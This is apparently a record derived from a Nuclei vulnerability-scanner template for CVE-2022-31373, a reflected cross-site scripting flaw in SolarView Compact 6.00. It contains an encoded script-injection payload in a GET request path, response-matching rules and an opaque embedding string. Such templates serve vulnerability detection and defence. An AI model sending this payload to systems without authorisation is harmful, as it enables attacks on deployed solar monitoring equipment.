# Slot: c82c1f59cfcafa71
## Domain
security/nuclei/medium

## Invariant
SolarView Compact 6.00 - Cross-Site Scripting

## Context
tags: cve2022, cve, xss, solarview, contec, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2022/CVE-2022-31373.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/Solar_AiConf.php/%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['/Solar_AiConf.php/"><script>alert(document.domain)</script>', 'HREF="Solar_Service.php"'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4vD6+CAK/gTyBA/4EhsO9wAPFQQUAQHq7AsK5uvD+vAC+RD8BP0FCwL46wTn9Ar7DAIU9PwG9fAPEf8DBxDBGwANCPPs+wAC7hQFE+7qAPLwA/gAFBcAGykD8ugPAuD/Nf73ffsT//gY9+/pC/f6FBfmBPD1BxkJ//UU8wYJCxHxEQcI/QIFFxADD+oACQzzBA7nEALwDyDj+vsJ/fDyDQn7+S8QyP8ZCQbnDRDtAPr7DgQT8/bqGwn99wQB+Oby6Rb8EwP9+eYiCvgF9/v48vgH7QIR/9UE+xYZ/e0E94H59Arx+AkFBfcXIv7Y7v8S6+v58/H77QwBLAMO7v0RDOICCwAf+/8DBvbdEfQECQv1+f7+CxQK3gv3DQD/9PEPAwf0IPT0GO779Q7w+wEKCQUBAAcRAPsK8QT18gAu95j7/vn4BhLv6wf6//4CDQgd/fsE+QA2FvsG8BoFAuf9GQb+Egb9EQEEBfQD/vQIAP7n+f3rBQUEB/P6CRL4FAz2

## Metadata
- source: marked
- severity: medium
